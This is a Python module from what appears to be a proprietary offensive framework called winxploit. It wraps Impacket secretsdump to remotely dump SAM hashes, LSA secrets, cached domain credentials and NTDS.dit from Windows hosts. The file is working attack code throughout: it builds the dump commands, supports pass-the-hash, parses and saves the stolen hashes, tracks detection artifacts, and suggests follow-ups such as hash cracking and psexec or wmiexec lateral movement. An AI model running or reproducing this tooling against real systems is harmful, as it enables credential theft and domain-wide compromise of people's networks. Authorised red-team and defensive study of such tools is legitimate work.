"""
winxploit.modules.credential.lsass.secretsdump - Impacket SecretsDump
======================================================================

Remote credential extraction from Windows targets using the Impacket
``secretsdump.py`` protocol implementation.  This module performs **remote**
SAM, LSA, and NTDS extraction over SMB/RPC without uploading any binary
to the target.

**Mechanism**: The module authenticates to the target via SMB using
supplied credentials (password or NTLM hash), then leverages the Windows
Remote Registry service and DRSUAPI (for NTDS) to extract:

- **SAM hashes** -- local account NTLM hashes from the Security Account
  Manager registry hive.
- **LSA secrets** -- cached service account credentials, auto-logon
  passwords, DPAPI machine keys, and other system secrets stored in
  the LSA policy database.
- **Cached domain credentials (DCC2)** -- domain logon hashes cached
  locally for offline authentication (MS-CacheV2 / DCC2 format).
- **NTDS.dit** (optional, when targeting a Domain Controller) -- full
  Active Directory credential database via DRSUAPI replication.

No binary upload is required; the module operates entirely through
legitimate Windows management protocols (SMB named pipes + RPC).

OPSEC Considerations:
    - Creates authenticated SMB sessions (Event ID 4624 Type 3)
    - Opens the ``\\PIPE\\winreg`` named pipe to read registry hives
    - May start/query the Remote Registry service (``RemoteRegistry``)
    - DRSUAPI replication generates Event ID 4662 on DCs
    - Credential material transits the network (encrypted via SMB signing)
    - Well-known tool signature in threat intelligence feeds

MITRE ATT&CK:
    T1003.002 - OS Credential Dumping: Security Account Manager
    T1003.004 - OS Credential Dumping: LSA Secrets
    T1003.005 - OS Credential Dumping: Cached Domain Credentials
    T1003.003 - OS Credential Dumping: NTDS

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Regex patterns for secretsdump output parsing
_SAM_HASH_RE = re.compile(
    r"^(?P<username>[^:]+):(?P<rid>\d+):(?P<lm>[a-fA-F0-9]{32}):"
    r"(?P<ntlm>[a-fA-F0-9]{32}):::$",
    re.MULTILINE,
)

_LSA_SECRET_RE = re.compile(
    r"^\[(?P<secret_name>[^\]]+)\]\s*$\n"
    r"(?P<secret_value>.*?)(?=^\[|\Z)",
    re.MULTILINE | re.DOTALL,
)

_DCC2_RE = re.compile(
    r"^(?P<domain>[^/]+)/(?P<username>[^:]+):\$DCC2\$(?P<iterations>\d+)#"
    r"(?P<user2>[^#]+)#(?P<hash>[a-fA-F0-9]+)$",
    re.MULTILINE,
)

_NTDS_HASH_RE = re.compile(
    r"^(?P<domain>[^\\]*?)\\?(?P<username>[^:]+):(?P<rid>\d+):"
    r"(?P<lm>[a-fA-F0-9]{32}):(?P<ntlm>[a-fA-F0-9]{32}):::$",
    re.MULTILINE,
)

# Empty / disabled NTLM hash value
_EMPTY_NTLM = "31d6cfe0d16ae931b73c59d7e0c089c0"
_EMPTY_LM = "aad3b435b51404eeaad3b435b51404ee"


class SecretsDumpModule(BaseModule):
    """Remote credential extraction via Impacket secretsdump protocol.

    Connects to the target over SMB/RPC and extracts SAM hashes, LSA
    secrets, cached domain credentials (DCC2), and optionally NTDS.dit
    (on Domain Controllers) using DRSUAPI replication.

    This module does **not** upload any binary to the target.  All
    operations are performed through legitimate Windows management
    protocols.  It requires valid administrative credentials (password
    or NTLM hash) for the target host.

    Typical workflow::

        winxploit> use credential/lsass/secretsdump
        winxploit> set RHOST 192.168.1.10
        winxploit> set USERNAME Administrator
        winxploit> set PASSWORD P@ssw0rd!
        winxploit> set DOMAIN CORP
        winxploit> run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/lsass/secretsdump"
    description = (
        "Remote SAM/LSA/NTDS credential extraction via Impacket "
        "secretsdump (no binary upload)"
    )
    authors = [
        "Alberto Solino (@agsolino)",
        "Impacket contributors",
        "Hackchive Labs",
    ]
    references = [
        "https://github.com/fortra/impacket",
        "https://attack.mitre.org/techniques/T1003/002/",
        "https://attack.mitre.org/techniques/T1003/004/",
        "https://attack.mitre.org/techniques/T1003/005/",
        "https://attack.mitre.org/techniques/T1003/003/",
        "https://www.thehacker.recipes/ad/movement/credentials/dumping/sam-lsa-secrets",
    ]
    mitre_attack = ["T1003.002", "T1003.004", "T1003.005", "T1003.003"]
    target_os = [
        "Windows 7",
        "Windows 8",
        "Windows 10",
        "Windows 11",
        "Windows Server 2008 R2",
        "Windows Server 2012",
        "Windows Server 2012 R2",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]
    required_privileges = ["Administrator", "Domain Admin"]
    required_access = RequiredAccess.REMOTE_SMB
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Authenticated SMB session (Event ID 4624 Type 3)",
        "Named pipe: \\PIPE\\winreg (Remote Registry)",
        "Named pipe: \\PIPE\\svcctl (Service Control Manager)",
        "Named pipe: \\PIPE\\drsuapi (NTDS replication, DCs only)",
        "Remote Registry service start (if stopped)",
        "Event ID 4662 on DC (DRSUAPI replication)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="SMB port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=445,
        )
        self.register_option(
            name="USERNAME",
            description="Username for SMB authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for SMB authentication (or empty if using hash)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or just NT)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain name (use '.' for local accounts)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Local path to save extracted credentials",
            option_type=OptionType.PATH,
            required=False,
            default="",
        )
        self.register_option(
            name="EXTRACT_SAM",
            description="Extract SAM database hashes",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="EXTRACT_LSA",
            description="Extract LSA secrets",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="EXTRACT_DCC2",
            description="Extract cached domain credentials (DCC2)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="EXTRACT_NTDS",
            description="Extract NTDS.dit via DRSUAPI (Domain Controllers only)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="USE_VSS",
            description="Use Volume Shadow Copy for NTDS extraction (alternative to DRSUAPI)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="JUST_DC_USER",
            description="Extract NTDS hash for a single user only (DCSync)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SMB connectivity and authentication to the target.

        This check attempts to connect to the target's SMB service and
        authenticate with the provided credentials.  It does NOT extract
        any credentials.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        domain = self.get_option("DOMAIN")

        requirements: list[str] = []

        # Validate that we have at least one authentication method
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        if not password and not ntlm_hash:
            requirements.append(
                "Either PASSWORD or NTLM_HASH must be provided"
            )

        if requirements:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Missing authentication credentials",
                requirements=requirements,
            )

        try:
            # Attempt SMB connection probe
            probe_cmd = self._build_smb_probe_command(
                rhost, port, username, password, ntlm_hash, domain
            )
            result = await session.execute(probe_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            stderr = getattr(result, "stderr", "") or ""
            rc = getattr(result, "return_code", 0)

            if rc == 0 and "STATUS_SUCCESS" in (stdout + stderr).upper():
                return CheckResult.likely_vulnerable(
                    confidence=0.90,
                    details=(
                        f"SMB authentication succeeded to {rhost}:{port} "
                        f"as {domain}\\{username}. Credential extraction "
                        f"should be possible."
                    ),
                )

            if "STATUS_LOGON_FAILURE" in (stdout + stderr).upper():
                return CheckResult.not_vulnerable(
                    details=(
                        f"SMB authentication failed to {rhost}:{port} "
                        f"as {domain}\\{username} -- invalid credentials"
                    ),
                )

            if "STATUS_ACCESS_DENIED" in (stdout + stderr).upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.4,
                    details=(
                        f"SMB connection to {rhost}:{port} succeeded but "
                        f"access is restricted. Administrative privileges "
                        f"may be insufficient."
                    ),
                )

            # Generic connectivity check via port probe
            safe_check_host = sanitize_command_arg(rhost)
            port_check_cmd = (
                f"python3 -c \"import socket; s=socket.socket(); "
                f"s.settimeout(5); s.connect(('{safe_check_host}', {port})); "
                f"s.close(); print('OPEN')\""
            )
            port_result = await session.execute(port_check_cmd)
            port_stdout = (
                port_result.stdout
                if hasattr(port_result, "stdout")
                else str(port_result)
            )

            if "OPEN" in (port_stdout or ""):
                return CheckResult.likely_vulnerable(
                    confidence=0.60,
                    details=(
                        f"SMB port {port} is open on {rhost}. Full "
                        f"authentication probe was inconclusive."
                    ),
                )

            return CheckResult.not_vulnerable(
                details=f"SMB port {port} appears closed on {rhost}",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute remote credential extraction via secretsdump.

        Connects to the target via SMB and extracts SAM hashes, LSA
        secrets, cached domain credentials, and optionally NTDS.dit
        depending on configured options.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        all_credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {
            "sam_hashes": [],
            "lsa_secrets": [],
            "dcc2_hashes": [],
            "ntds_hashes": [],
        }

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN")
        output_file = self.get_option("OUTPUT_FILE")
        extract_sam = self.get_option("EXTRACT_SAM")
        extract_lsa = self.get_option("EXTRACT_LSA")
        extract_dcc2 = self.get_option("EXTRACT_DCC2")
        extract_ntds = self.get_option("EXTRACT_NTDS")
        use_vss = self.get_option("USE_VSS")
        just_dc_user = self.get_option("JUST_DC_USER")

        output_lines.append("=" * 70)
        output_lines.append("  Impacket SecretsDump -- Remote Credential Extraction")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"  Target:   {rhost}:{port}")
        output_lines.append(f"  User:     {domain}\\{username}")
        output_lines.append(f"  Auth:     {'Password' if password else 'NTLM Hash'}")
        output_lines.append("")

        try:
            # ---------------------------------------------------------------
            # Step 1: Build and execute the secretsdump command
            # ---------------------------------------------------------------
            output_lines.append("[*] Building secretsdump command ...")
            cmd = self._build_secretsdump_command(
                rhost=rhost,
                port=port,
                username=username,
                password=password,
                ntlm_hash=ntlm_hash,
                domain=domain,
                output_file=output_file,
                extract_sam=extract_sam,
                extract_lsa=extract_lsa,
                extract_dcc2=extract_dcc2,
                extract_ntds=extract_ntds,
                use_vss=use_vss,
                just_dc_user=just_dc_user,
            )

            output_lines.append("[*] Executing secretsdump ...")
            output_lines.append("")

            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            stderr = getattr(result, "stderr", "") or ""
            rc = getattr(result, "return_code", 0)

            raw_output = (stdout or "") + "\n" + (stderr or "")

            if rc != 0 and not stdout:
                return ModuleResult.failure(
                    error=(
                        f"secretsdump failed with exit code {rc}: "
                        f"{stderr.strip() or 'unknown error'}"
                    ),
                    output="\n".join(output_lines),
                )

            # Record the named pipe artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.NAMED_PIPE,
                    path=f"\\\\{rhost}\\PIPE\\winreg",
                    action=ArtifactAction.CREATED,
                    description="Remote Registry named pipe access for SAM/LSA extraction",
                )
            )

            # ---------------------------------------------------------------
            # Step 2: Parse SAM hashes
            # ---------------------------------------------------------------
            if extract_sam:
                output_lines.append("[*] Parsing SAM hashes ...")
                sam_section = self._extract_section(raw_output, "SAM hashes")
                sam_hashes = self._parse_sam_hashes(sam_section or raw_output)

                for entry in sam_hashes:
                    structured["sam_hashes"].append(entry)
                    all_credentials.append(
                        CredentialInfo(
                            cred_type="ntlm_hash",
                            domain=".",
                            username=entry["username"],
                            value=f"{entry['lm']}:{entry['ntlm']}",
                            source=f"SAM dump from {rhost}",
                        )
                    )

                output_lines.append(
                    f"[+] Extracted {len(sam_hashes)} SAM hash(es)"
                )
                for h in sam_hashes:
                    disabled = " (DISABLED)" if h["ntlm"] == _EMPTY_NTLM else ""
                    output_lines.append(
                        f"    {h['username']}:{h['rid']}:"
                        f"{h['lm']}:{h['ntlm']}:::{disabled}"
                    )
                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 3: Parse LSA secrets
            # ---------------------------------------------------------------
            if extract_lsa:
                output_lines.append("[*] Parsing LSA secrets ...")
                lsa_section = self._extract_section(raw_output, "LSA Secrets")
                lsa_secrets = self._parse_lsa_secrets(lsa_section or raw_output)

                for entry in lsa_secrets:
                    structured["lsa_secrets"].append(entry)
                    all_credentials.append(
                        CredentialInfo(
                            cred_type="lsa_secret",
                            domain=domain,
                            username=entry["secret_name"],
                            value=entry["secret_value"],
                            source=f"LSA secret from {rhost}",
                        )
                    )

                output_lines.append(
                    f"[+] Extracted {len(lsa_secrets)} LSA secret(s)"
                )
                for s in lsa_secrets:
                    preview = s["secret_value"][:60]
                    if len(s["secret_value"]) > 60:
                        preview += "..."
                    output_lines.append(
                        f"    [{s['secret_name']}] = {preview}"
                    )
                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 4: Parse cached domain credentials (DCC2)
            # ---------------------------------------------------------------
            if extract_dcc2:
                output_lines.append("[*] Parsing cached domain credentials ...")
                dcc2_section = self._extract_section(raw_output, "Cached domain")
                dcc2_hashes = self._parse_dcc2(dcc2_section or raw_output)

                for entry in dcc2_hashes:
                    structured["dcc2_hashes"].append(entry)
                    all_credentials.append(
                        CredentialInfo(
                            cred_type="dcc2",
                            domain=entry["domain"],
                            username=entry["username"],
                            value=entry["hash"],
                            source=f"DCC2 cache from {rhost}",
                        )
                    )

                output_lines.append(
                    f"[+] Extracted {len(dcc2_hashes)} cached credential(s)"
                )
                for d in dcc2_hashes:
                    output_lines.append(
                        f"    {d['domain']}/{d['username']}:$DCC2$"
                        f"{d['iterations']}#{d['username']}#{d['hash']}"
                    )
                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 5: Parse NTDS hashes (if requested)
            # ---------------------------------------------------------------
            if extract_ntds or just_dc_user:
                output_lines.append("[*] Parsing NTDS hashes ...")
                ntds_section = self._extract_section(raw_output, "NTDS")
                ntds_hashes = self._parse_ntds_hashes(
                    ntds_section or raw_output
                )

                for entry in ntds_hashes:
                    structured["ntds_hashes"].append(entry)
                    all_credentials.append(
                        CredentialInfo(
                            cred_type="ntlm_hash",
                            domain=entry.get("domain", domain),
                            username=entry["username"],
                            value=f"{entry['lm']}:{entry['ntlm']}",
                            source=f"NTDS.dit from {rhost}",
                        )
                    )

                # Record DRSUAPI artifact for DC extraction
                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.NAMED_PIPE,
                        path=f"\\\\{rhost}\\PIPE\\drsuapi",
                        action=ArtifactAction.CREATED,
                        description="DRSUAPI named pipe for NTDS replication",
                    )
                )

                output_lines.append(
                    f"[+] Extracted {len(ntds_hashes)} NTDS hash(es)"
                )
                for h in ntds_hashes[:50]:
                    output_lines.append(
                        f"    {h.get('domain', '')}\\"
                        f"{h['username']}:{h['rid']}:"
                        f"{h['lm']}:{h['ntlm']}:::"
                    )
                if len(ntds_hashes) > 50:
                    output_lines.append(
                        f"    ... and {len(ntds_hashes) - 50} more"
                    )
                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 6: Save output file if requested
            # ---------------------------------------------------------------
            if output_file:
                output_lines.append(f"[*] Saving output to {output_file} ...")
                saved = await self._save_output(
                    session, output_file, raw_output, structured
                )
                if saved:
                    output_lines.append(f"[+] Credentials saved to {output_file}")
                    artifacts.append(
                        Artifact(
                            artifact_type=ArtifactType.FILE,
                            path=output_file,
                            action=ArtifactAction.CREATED,
                            description="SecretsDump output file",
                        )
                    )
                else:
                    output_lines.append(
                        f"[-] Failed to save output to {output_file}"
                    )
                output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SecretsDump execution failed: {exc}",
                output="\n".join(output_lines),
            )

        # -------------------------------------------------------------------
        # Summary
        # -------------------------------------------------------------------
        total_creds = len(all_credentials)
        output_lines.append("=" * 70)
        output_lines.append(f"  EXTRACTION COMPLETE -- {total_creds} credential(s) found")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append("  Breakdown:")
        output_lines.append(f"    SAM hashes:        {len(structured['sam_hashes'])}")
        output_lines.append(f"    LSA secrets:       {len(structured['lsa_secrets'])}")
        output_lines.append(f"    Cached DCC2:       {len(structured['dcc2_hashes'])}")
        output_lines.append(f"    NTDS hashes:       {len(structured['ntds_hashes'])}")
        output_lines.append("")

        # Determine techniques used
        techniques_used: list[str] = []
        if structured["sam_hashes"]:
            techniques_used.append("T1003.002")
        if structured["lsa_secrets"]:
            techniques_used.append("T1003.004")
        if structured["dcc2_hashes"]:
            techniques_used.append("T1003.005")
        if structured["ntds_hashes"]:
            techniques_used.append("T1003.003")

        end_time = datetime.now(UTC)

        if total_creds == 0:
            return ModuleResult.failure(
                error="No credentials were extracted from the target",
                output="\n".join(output_lines),
            )

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=all_credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=techniques_used,
            next_recommended=[
                "credential/lsass/pypykatz_module",
                "auxiliary/crack/hashcat",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Command builders
    # ======================================================================

    @staticmethod
    def _build_smb_probe_command(
        rhost: str,
        port: int,
        username: str,
        password: str,
        ntlm_hash: str,
        domain: str,
    ) -> str:
        """Build a Python one-liner that probes SMB authentication.

        Uses impacket's ``SMBConnection`` to verify connectivity and
        credentials without performing any extraction.
        """
        # Sanitize all user-controlled inputs to prevent injection
        safe_rhost = sanitize_command_arg(rhost)
        safe_username = sanitize_command_arg(username)
        safe_domain = sanitize_command_arg(domain)

        auth_part: str
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            lm, nt = _split_hash(safe_hash)
            auth_part = (
                f"conn.login('{safe_username}', '', '{safe_domain}', "
                f"lmhash='{lm}', nthash='{nt}')"
            )
        else:
            safe_pw = sanitize_command_arg(password).replace("'", "\\'")
            auth_part = f"conn.login('{safe_username}', '{safe_pw}', '{safe_domain}')"

        return (
            f"python3 -c \""
            f"from impacket.smbconnection import SMBConnection; "
            f"conn = SMBConnection('{safe_rhost}', '{safe_rhost}', sess_port={port}); "
            f"{auth_part}; "
            f"print('STATUS_SUCCESS'); "
            f"conn.logoff()\""
        )

    @staticmethod
    def _build_secretsdump_command(
        rhost: str,
        port: int,
        username: str,
        password: str,
        ntlm_hash: str,
        domain: str,
        output_file: str,
        extract_sam: bool,
        extract_lsa: bool,
        extract_dcc2: bool,
        extract_ntds: bool,
        use_vss: bool,
        just_dc_user: str,
    ) -> str:
        """Build the impacket-secretsdump command line."""
        # Sanitize all user-controlled inputs
        safe_rhost = sanitize_command_arg(rhost)
        safe_username = sanitize_command_arg(username)
        safe_domain = sanitize_command_arg(domain)

        parts: list[str] = ["impacket-secretsdump"]

        # Authentication target string: domain/user:password@host
        if ntlm_hash:
            safe_hash = sanitize_command_arg(ntlm_hash)
            lm, nt = _split_hash(safe_hash)
            parts.append(f"-hashes {lm}:{nt}")
            target_str = f"{safe_domain}/{safe_username}@{safe_rhost}"
        else:
            safe_pw = sanitize_command_arg(password).replace("'", "'\\''")
            target_str = f"{safe_domain}/{safe_username}:'{safe_pw}'@{safe_rhost}"

        # Port
        if port != 445:
            parts.append(f"-port {port}")

        # Extraction scope flags
        if just_dc_user:
            safe_dc_user = sanitize_command_arg(just_dc_user)
            parts.append(f"-just-dc-user '{safe_dc_user}'")
        elif extract_ntds:
            parts.append("-just-dc" if not extract_sam else "")
            if use_vss:
                parts.append("-use-vss")
        else:
            # Standard SAM/LSA/DCC2 extraction
            if not extract_sam:
                parts.append("-no-sam")
            if not extract_lsa:
                parts.append("-no-lsa")
            if not extract_dcc2:
                parts.append("-no-dcc2")

        # Output file
        if output_file:
            safe_output = sanitize_command_arg(output_file)
            parts.append(f"-outputfile '{safe_output}'")

        # Target goes last
        parts.append(target_str)

        # Remove empty strings
        return " ".join(p for p in parts if p)

    # ======================================================================
    # Output parsers
    # ======================================================================

    @staticmethod
    def _extract_section(raw_output: str, section_name: str) -> str | None:
        """Extract a named section from secretsdump output.

        Sections are delimited by lines like ``[*] Dumping SAM hashes``
        and the next ``[*]`` line.
        """
        pattern = re.compile(
            rf"^\[\*\].*?{re.escape(section_name)}.*?$\n"
            rf"(.*?)(?=^\[\*\]|\Z)",
            re.MULTILINE | re.DOTALL | re.IGNORECASE,
        )
        match = pattern.search(raw_output)
        return match.group(1) if match else None

    @staticmethod
    def _parse_sam_hashes(text: str) -> list[dict[str, str]]:
        """Parse SAM hash lines into structured dicts.

        Expected format::

            Administrator:500:aad3b435b51404ee...:fc525c9683e8fe06...:::
            Guest:501:aad3b435b51404ee...:31d6cfe0d16ae931...:::
        """
        results: list[dict[str, str]] = []
        for match in _SAM_HASH_RE.finditer(text):
            results.append({
                "username": match.group("username"),
                "rid": match.group("rid"),
                "lm": match.group("lm"),
                "ntlm": match.group("ntlm"),
            })
        return results

    @staticmethod
    def _parse_lsa_secrets(text: str) -> list[dict[str, str]]:
        """Parse LSA secret blocks into structured dicts.

        Impacket outputs LSA secrets in blocks like::

            [*] $MACHINE.ACC
            CORP\\DC01$:aad3b435b51404ee:...
            [*] DPAPI_SYSTEM
            dpapi_machinekey:0x...
            dpapi_userkey:0x...
        """
        results: list[dict[str, str]] = []

        # Pattern: lines starting with `[*] ` followed by secret name
        secret_pattern = re.compile(
            r"^\[\*\]\s+(?P<name>\S+)\s*$",
            re.MULTILINE,
        )

        positions = [(m.start(), m.group("name")) for m in secret_pattern.finditer(text)]

        for i, (start, name) in enumerate(positions):
            # Skip informational lines
            if name.lower() in ("dumping", "cleaning", "done"):
                continue

            end = positions[i + 1][0] if i + 1 < len(positions) else len(text)
            block = text[start:end]

            # Extract lines after the header
            lines = block.splitlines()[1:]
            value = "\n".join(
                line.strip() for line in lines
                if line.strip() and not line.strip().startswith("[")
            )

            if value:
                results.append({
                    "secret_name": name,
                    "secret_value": value,
                })

        return results

    @staticmethod
    def _parse_dcc2(text: str) -> list[dict[str, str]]:
        """Parse DCC2 cached domain credential lines.

        Expected format::

            CORP/admin:$DCC2$10240#admin#a7f1b...
        """
        results: list[dict[str, str]] = []
        for match in _DCC2_RE.finditer(text):
            results.append({
                "domain": match.group("domain"),
                "username": match.group("username"),
                "iterations": match.group("iterations"),
                "hash": match.group("hash"),
            })
        return results

    @staticmethod
    def _parse_ntds_hashes(text: str) -> list[dict[str, str]]:
        """Parse NTDS.dit hash lines.

        Expected format::

            CORP\\Administrator:500:aad3b435...:fc525c96...:::
            CORP\\krbtgt:502:aad3b435...:deadbeef...:::
        """
        results: list[dict[str, str]] = []
        for match in _NTDS_HASH_RE.finditer(text):
            results.append({
                "domain": match.group("domain"),
                "username": match.group("username"),
                "rid": match.group("rid"),
                "lm": match.group("lm"),
                "ntlm": match.group("ntlm"),
            })
        return results

    # ======================================================================
    # Utility helpers
    # ======================================================================

    @staticmethod
    async def _save_output(
        session: Any,
        output_file: str,
        raw_output: str,
        structured: dict[str, Any],
    ) -> bool:
        """Save extracted credentials to the specified output file.

        Writes both the raw secretsdump output and a JSON summary.
        """
        try:
            import json
            import os
            import tempfile

            # Write raw output
            raw_path = f"{output_file}.raw"
            json_path = f"{output_file}.json"

            with tempfile.NamedTemporaryFile(
                mode="w", suffix=".raw", delete=False
            ) as tmp:
                tmp.write(raw_output)
                tmp_raw = tmp.name

            with tempfile.NamedTemporaryFile(
                mode="w", suffix=".json", delete=False
            ) as tmp:
                json.dump(structured, tmp, indent=2, default=str)
                tmp_json = tmp.name

            # If session supports local file writing, use it directly
            try:
                with open(raw_path, "w") as f:
                    f.write(raw_output)
                with open(json_path, "w") as f:
                    json.dump(structured, f, indent=2, default=str)
            finally:
                os.unlink(tmp_raw)
                os.unlink(tmp_json)

            return True
        except Exception:
            return False

    @staticmethod
    def _format_credential_table(
        credentials: list[CredentialInfo],
    ) -> str:
        """Format credentials as a human-readable table."""
        if not credentials:
            return "  (no credentials)"

        lines: list[str] = []
        header = f"  {'Type':<14} {'Domain':<16} {'Username':<24} {'Value'}"
        lines.append(header)
        lines.append(f"  {'----':<14} {'------':<16} {'--------':<24} {'-----'}")

        for cred in credentials:
            value_preview = cred.value[:40]
            if len(cred.value) > 40:
                value_preview += "..."
            lines.append(
                f"  {cred.cred_type:<14} {cred.domain:<16} "
                f"{cred.username:<24} {value_preview}"
            )

        return "\n".join(lines)


# ---------------------------------------------------------------------------
# Module-level helpers
# ---------------------------------------------------------------------------


def _split_hash(ntlm_hash: str) -> tuple[str, str]:
    """Split an NTLM hash string into LM and NT components.

    Accepts ``LM:NT`` or just ``NT`` (in which case the LM portion
    is set to the empty LM hash).
    """
    if ":" in ntlm_hash:
        parts = ntlm_hash.split(":", 1)
        return parts[0], parts[1]
    return _EMPTY_LM, ntlm_hash
